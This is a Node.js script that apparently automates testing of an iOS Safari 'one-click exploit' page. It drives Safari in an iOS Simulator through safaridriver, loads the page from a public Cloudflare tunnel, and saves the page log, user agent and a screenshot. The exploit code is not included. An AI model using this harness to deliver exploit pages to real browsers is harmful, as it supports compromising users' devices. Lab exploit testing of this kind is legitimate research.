// Real iOS Safari exploit test — drives Safari inside a booted iOS Simulator
// on a macOS GitHub runner via safaridriver (WebDriver). Opens the one-click
// exploit page through the public tunnel; the beacon POSTs back to the lab server.
const HOST = 'http://127.0.0.1:4444';
const TARGET = process.env.TARGET_URL || 'https://cabinets-voluntary-characteristic-hub.trycloudflare.com/bs-try.html';
const fs = require('fs');

async function wd(method, path, body) {
  const res = await fetch(HOST + path, {
    method,
    headers: { 'Content-Type': 'application/json' },
    body: body ? JSON.stringify(body) : undefined
  });
  const j = await res.json().catch(() => null);
  const v = j && j.value !== undefined ? j.value : j;
  if (v && v.error) throw new Error(v.error + ': ' + v.message);
  return v;
}

(async () => {
  console.log('Creating WebDriver session: Safari on iOS Simulator...');
  const cap = await wd('POST', '/session', {
    capabilities: { alwaysMatch: { browserName: 'safari' }, firstMatch: [{}] }
  });
  const sid = cap.sessionId;
  console.log('session:', sid);

  console.log('Opening:', TARGET);
  await wd('POST', `/session/${sid}/url`, { url: TARGET });
  await new Promise(r => setTimeout(r, 8000));

  const log = await wd('POST', `/session/${sid}/execute/sync`, {
    script: 'return document.getElementById("log") ? document.getElementById("log").textContent : "(no log element)"',
    args: []
  });
  console.log('=== PAGE LOG ===\n' + log);

  const ua = await wd('POST', `/session/${sid}/execute/sync`, { script: 'return navigator.userAgent', args: [] });
  console.log('=== REAL iOS UA ===\n' + ua);

  fs.mkdirSync('results', { recursive: true });
  fs.writeFileSync('results/page_log.txt', String(log));
  fs.writeFileSync('results/ua.txt', String(ua));

  try {
    const shot = await wd('POST', `/session/${sid}/screenshot`, {});
    fs.writeFileSync('results/safari_ios.png', Buffer.from(shot, 'base64'));
    console.log('screenshot saved: results/safari_ios.png');
  } catch (e) { console.log('screenshot failed:', e.message); }

  console.log('SAFARIDRIVER_DONE');
  await wd('DELETE', `/session/${sid}`, {}).catch(() => {});
})().catch(e => { console.error('FATAL', e); process.exit(1); });
